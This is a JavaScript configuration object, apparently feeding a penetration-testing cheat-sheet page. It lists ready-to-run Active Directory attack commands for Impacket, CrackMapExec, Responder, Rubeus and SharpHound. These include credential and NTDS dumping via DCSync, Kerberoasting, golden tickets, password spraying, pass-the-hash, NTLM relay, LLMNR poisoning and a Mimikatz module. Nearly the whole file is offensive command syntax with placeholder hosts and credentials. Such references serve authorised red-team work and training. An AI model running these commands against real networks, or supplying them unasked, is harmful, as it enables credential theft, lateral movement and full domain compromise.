const toolsAdConfig = {
  "background": "../assets/images/atlantis.png",
  "tools":
  [
    {
      "id": "impacket",
      "name": "Impacket",
      "desc": "Python tools for AD and protocol abuse",
      "lines": [
        {
          "c": "---- Common -----"
        },
        "[PsExec] — psexec.py domain/user:pass@<IP>",
        "[WMIExec] — wmiexec.py domain/user:pass@<IP>",
        "[SMBExec] — smbexec.py domain/user:pass@<IP>",
        "[Secrets dump] — secretsdump.py domain/user:pass@<IP>",
        {
          "c": "---- Kerberos -----"
        },
        "[Kerberoast] — GetUserSPNs.py domain/user:pass -dc-ip <IP> -request",
        "[AS-REP roast] — GetNPUsers.py domain/ -usersfile users.txt -no-pass -dc-ip <IP>",
        "[Request TGT] — getTGT.py domain/user:pass -dc-ip <IP>",
        "[Golden ticket] — ticketer.py -nthash <HASH> -domain-sid <SID> -domain domain user",
        {
          "c": "---- Access & Loot -----"
        },
        "[SMB client] — smbclient.py domain/user:pass@<IP>",
        "[MSSQL client] — mssqlclient.py domain/user:pass@<IP> -windows-auth",
        "[NTLM relay] — ntlmrelayx.py -tf targets.txt -smb2support",
        "[Dump NTDS (DCSync)] — secretsdump.py -just-dc domain/user:pass@<IP>"
      ]
    },
    {
      "id": "cme",
      "name": "CrackMapExec",
      "desc": "Spray creds, move laterally, enumerate AD",
      "lines": [
        {
          "c": "---- Common -----"
        },
        "[Auth check] — crackmapexec smb <IP> -u user -p password",
        "[Spray creds] — crackmapexec smb <IP> -u users.txt -p passwords.txt",
        "[Local auth] — crackmapexec smb <IP> -u user -p password --local-auth",
        "[Pass the hash] — crackmapexec smb <IP> -u user -H <HASH>",
        {
          "c": "---- Enumeration -----"
        },
        "[Shares] — crackmapexec smb <IP> -u user -p password --shares",
        "[Users] — crackmapexec smb <IP> -u user -p password --users",
        "[Groups] — crackmapexec smb <IP> -u user -p password --groups",
        "[Sessions] — crackmapexec smb <IP> -u user -p password --sessions",
        "[Logged-on users] — crackmapexec smb <IP> -u user -p password --loggedon-users",
        {
          "c": "---- Execution -----"
        },
        "[Run command] — crackmapexec smb <IP> -u user -p password -x whoami",
        "[Run PowerShell] — crackmapexec smb <IP> -u user -p password -X \"whoami\"",
        "[Mimikatz module] — crackmapexec smb <IP> -u user -p password -M mimikatz",
        {
          "c": "---- Scope -----"
        },
        "[Scan subnet] — crackmapexec smb 192.168.1.0/24 -u user -p password"
      ]
    },
    {
      "id": "responder",
      "name": "Responder",
      "desc": "Poison LLMNR/NBT-NS to capture hashes",
      "lines": [
        {
          "c": "---- Common -----"
        },
        "[Standard listen] — sudo responder -I eth0",
        "[Analyze mode (passive)] — sudo responder -I eth0 -A",
        {
          "c": "---- Options -----"
        },
        "[Force WPAD auth] — sudo responder -I eth0 -w",
        "[Log to file] — sudo responder -I eth0 -wf",
        "[Disable ESS] — sudo responder -I eth0 --disable-ess",
        {
          "c": "---- Related -----"
        },
        "[NTLM relay captured hashes] — ntlmrelayx.py -tf targets.txt -smb2support",
        "[Crack captured hash] — hashcat -m 5600 hashes.txt <wordlist>"
      ]
    },
    {
      "id": "rubeus",
      "name": "Rubeus",
      "desc": "Kerberos ticket attacks (roasting, etc.)",
      "lines": [
        {
          "c": "---- Common -----"
        },
        "[Kerberoast] — Rubeus.exe kerberoast /outfile:hashes.txt",
        "[AS-REP roast] — Rubeus.exe asreproast /outfile:hashes.txt",
        {
          "c": "---- Tickets -----"
        },
        "[Ask TGT] — Rubeus.exe asktgt /user:user /password:pass /domain:domain",
        "[Pass the ticket] — Rubeus.exe ptt /ticket:<BASE64>",
        "[Renew ticket] — Rubeus.exe renew /ticket:<BASE64>",
        "[Dump tickets] — Rubeus.exe dump",
        {
          "c": "---- Brute / Spray -----"
        },
        "[Password spray] — Rubeus.exe brute /password:Summer2024 /outfile:hashes.txt"
      ]
    },
    {
      "id": "sharphound",
      "name": "SharpHound",
      "desc": "Collect AD data for BloodHound",
      "lines": [
        {
          "c": "---- Common -----"
        },
        "[Collect all] — SharpHound.exe -c All",
        "[DC only (stealthy)] — SharpHound.exe -c DCOnly",
        {
          "c": "---- Collection methods -----"
        },
        "[Sessions] — SharpHound.exe -c Session",
        "[Logged-on users] — SharpHound.exe -c LoggedOn",
        "[ACLs] — SharpHound.exe -c ACL",
        "[Trusts] — SharpHound.exe -c Trusts",
        {
          "c": "---- Output -----"
        },
        "[Custom output dir] — SharpHound.exe -c All --outputdirectory C:\\temp",
        "[Custom zip name] — SharpHound.exe -c All --zipfilename loot.zip"
      ]
    }
  ]
};
